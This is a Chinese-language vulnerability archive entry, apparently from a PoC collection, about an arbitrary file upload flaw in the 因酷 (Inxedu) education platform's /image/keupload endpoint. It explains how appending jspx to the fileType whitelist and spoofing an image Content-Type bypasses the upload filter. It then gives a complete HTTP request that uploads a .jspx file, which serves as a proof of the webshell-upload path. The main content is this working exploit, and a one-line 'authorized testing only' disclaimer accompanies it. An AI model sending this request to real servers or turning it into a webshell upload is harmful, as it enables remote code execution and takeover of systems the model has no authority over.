---
title: 因酷教育平台 /image/keupload 文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: ''
product: 因酷教育平台
published: '2026-02-06'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/qWciVpNsu2NNUzFmkpMZggQr-25UA-z4RLQkL9HWG7mJAkQYgPa-fFJcwOScwHr3wyPBKA90GiCKLq4x1JSSUW93qqd3BlP-9mxDnwssMtc
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%9B%A0%E9%85%B7%E6%95%99%E8%82%B2%E8%BD%AF%E4%BB%B6/%E5%9B%A0%E9%85%B7%E6%95%99%E8%82%B2%E8%BD%AF%E4%BB%B6%E5%BC%80%E6%BA%90%E7%BD%91%E6%A0%A1%E7%A8%8B%E5%BA%8Fgok4%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-7723.html
- https://zone.ci/secarticles/wx/493004.html
- https://github.com/admin772/POC
- https://bdziyi.com/66077/
- https://shu1l.github.io/2021/02/16/ssm-kuang-jia-shen-ji-xue-xi-yin-ku-wang-xiao-zai-xian-jiao-yu-xi-tong-shen-ji/
- http://16hangbo.com/jsrz/956.html
---

# 因酷教育平台 /image/keupload 文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qWciVpNsu2NNUzFmkpMZggQr-25UA-z4RLQkL9HWG7mJAkQYgPa-fFJcwOScwHr3wyPBKA90GiCKLq4x1JSSUW93qqd3BlP-9mxDnwssMtc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：因酷教育平台
- **收录日期**：2026-02-06
- **PoC 状态**：Public

## 描述

因酷教育平台的 /image/keupload 接口存在任意文件上传漏洞。该接口未对上传文件的后缀名进行严格校验，仅通过URL参数 fileType 做简单的白名单伪校验，攻击者可通过在 fileType 中追加jspx后缀、修改上传文件的Content-Type为图片类型，绕过过滤机制上传jspx格式的恶意Webshell文件，进而执行任意代码并控制服务器。

## PoC

```http
POST /image/keupload?param=image&fileType=jpg,gif,png,jpeg,jspx HTTP/1.1
Host: 
Content-Type: multipart/form-data; boundary=---------------------------308436435515370414691526924874
Content-Length: 416
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:128.0) Gecko/20100101 Firefox/128.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/png,image/svg+xml,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate
Connection: close
Upgrade-Insecure-Requests: 1
Priority: u=4

-----------------------------308436435515370414691526924874
Content-Disposition: form-data; name="imgFile"; filename="1.jspx"
Content-Type: image/jpeg

<?xml version="1.0" encoding="UTF-8"?>
<jsp:root xmlns:jsp="http://java.sun.com/JSP/Page" version="2.1">
    <jsp:directive.page contentType="text/html; charset=UTF-8"/>
    hello
</jsp:root>
-----------------------------308436435515370414691526924874--
```

独立文件：[`pocs/2026/2026_因酷教育平台-image-keupload-文件上传漏洞.http`](../../pocs/2026/2026_因酷教育平台-image-keupload-文件上传漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%9B%A0%E9%85%B7%E6%95%99%E8%82%B2%E8%BD%AF%E4%BB%B6/%E5%9B%A0%E9%85%B7%E6%95%99%E8%82%B2%E8%BD%AF%E4%BB%B6%E5%BC%80%E6%BA%90%E7%BD%91%E6%A0%A1%E7%A8%8B%E5%BA%8Fgok4%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-7723.html
- https://zone.ci/secarticles/wx/493004.html
- https://github.com/admin772/POC
- https://bdziyi.com/66077/
- https://shu1l.github.io/2021/02/16/ssm-kuang-jia-shen-ji-xue-xi-yin-ku-wang-xiao-zai-xian-jiao-yu-xi-tong-shen-ji/
- http://16hangbo.com/jsrz/956.html
